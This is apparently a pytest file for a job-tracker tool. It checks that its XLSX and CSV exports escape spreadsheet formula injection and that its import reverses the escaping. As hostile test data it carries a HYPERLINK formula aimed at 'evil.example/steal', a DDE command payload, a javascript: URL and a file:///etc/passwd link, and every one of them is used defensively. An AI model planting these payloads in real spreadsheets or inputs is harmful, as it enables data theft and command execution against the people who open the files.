"""H3: tracker exports never contain live formulas, and the import undoes the escaping."""

from __future__ import annotations

import csv

import pytest

from jobpilot import db
from jobpilot.tracker import layout, xlsx

EVIL_COMPANY = '=HYPERLINK("http://evil.example/steal","Acme")'
EVIL_NOTES = "+cmd|' /C calc'!A0"


def seed_hostile_rows() -> None:
    now = db.utc_now()
    first = db.insert("jobs", {"source": "manual", "company": EVIL_COMPANY, "title": "@SUM(1+1)",
                               "location": "-2+3", "salary_text": "\tTab lead", "url": "javascript:alert(1)",
                               "source_job_id": "=1+1", "status": "applied", "first_seen": now, "last_seen": now})
    second = db.insert("jobs", {"source": "manual", "company": "Plain Co", "title": "Engineer",
                                "url": "https://plain.example/jobs/1", "status": "applied",
                                "first_seen": now, "last_seen": now})
    db.insert("applications", {"job_id": first, "channel": "email", "status": "applied",
                               "date_applied": "2026-03-01", "notes": EVIL_NOTES})
    db.insert("applications", {"job_id": second, "channel": "ats", "status": "applied",
                               "date_applied": "2026-03-02", "notes": "'=already quoted"})


@pytest.mark.parametrize("value, escaped", [
    ("=1+1", "'=1+1"), ("+1", "'+1"), ("-1", "'-1"), ("@x", "'@x"), ("\tx", "'\tx"), ("\rx", "'\rx"),
    ("'=x", "''=x"), ("''", "'''"), ("'plain", "'plain"), ("plain", "plain"), ("", ""), (5, 5), (None, None),
])
def test_escape_round_trips(value, escaped):
    assert layout.escape_cell(value) == escaped
    assert layout.unescape_cell(escaped) == value


def test_safe_link_only_http():
    assert layout.safe_link("https://x.example/a") == "https://x.example/a"
    assert layout.safe_link("HTTP://x.example") == "HTTP://x.example"
    for bad in ("javascript:alert(1)", "file:///etc/passwd", "=HYPERLINK(1)", None, ""):
        assert layout.safe_link(bad) is None


def test_xlsx_export_has_no_formulas_and_safe_links(initialised, cli, tmp_path):
    openpyxl = pytest.importorskip("openpyxl")
    seed_hostile_rows()
    target = tmp_path / "t.xlsx"
    assert cli("app", "export", "--xlsx", target).code == 0
    sheet = openpyxl.load_workbook(target)["Tracker"]
    for row in sheet.iter_rows(min_row=2, max_row=3):
        for cell in row:
            if isinstance(cell.value, str):
                assert cell.data_type == "s", (cell.coordinate, cell.value)
                assert not cell.value.startswith(layout.FORMULA_PREFIXES), cell.coordinate
    company = sheet.cell(row=2, column=layout.KEYS.index("company") + 1)
    assert company.value == "'" + EVIL_COMPANY
    link_col = layout.KEYS.index("link") + 1
    assert sheet.cell(row=2, column=link_col).hyperlink is None
    assert sheet.cell(row=3, column=link_col).hyperlink.target == "https://plain.example/jobs/1"


def test_csv_export_prefixes_formula_text(initialised, cli, tmp_path):
    seed_hostile_rows()
    target = tmp_path / "t.csv"
    assert cli("app", "export", "--csv", target).code == 0
    with target.open(encoding="utf-8-sig", newline="") as handle:
        rows = list(csv.reader(handle))
    header, first = rows[0], rows[1]
    record = dict(zip(header, first))
    assert record["Company"] == "'" + EVIL_COMPANY
    assert record["Response / Notes"] == "'" + EVIL_NOTES
    assert record["Job ID"] == "'=1+1" and record["Role"] == "'@SUM(1+1)"
    for row in rows[1:]:
        assert not any(cell.startswith(layout.FORMULA_PREFIXES) for cell in row)


@pytest.mark.parametrize("kind", ["xlsx", "csv"])
def test_export_then_import_is_idempotent(initialised, cli, tmp_path, kind):
    if kind == "xlsx":
        pytest.importorskip("openpyxl")
    seed_hostile_rows()
    target = tmp_path / f"t.{kind}"
    before = db.query("SELECT company, title, source_job_id, notes FROM jobs j "
                      "JOIN applications a ON a.job_id = j.id ORDER BY a.id")
    assert cli("app", "export", f"--{kind}", target).code == 0
    result = cli("app", "import", f"--{kind}", target, "--json")
    assert result.code == 0, result.out
    data = result.json["data"]
    assert (data["created"], data["updated"], data["skipped"]) == (0, 0, 0), data
    after = db.query("SELECT company, title, source_job_id, notes FROM jobs j "
                     "JOIN applications a ON a.job_id = j.id ORDER BY a.id")
    assert after == before
    assert after[1]["notes"] == "'=already quoted"


def test_rows_from_table_unescapes():
    rows = xlsx.rows_from_table([list(layout.HEADERS),
                                 [1, "2026-03-01", "'=Acme", "'+Role", None, None, None, None,
                                  "Applied", None, "''=x", None, None]])
    assert rows[0]["company"] == "=Acme" and rows[0]["role"] == "+Role" and rows[0]["notes"] == "'=x"
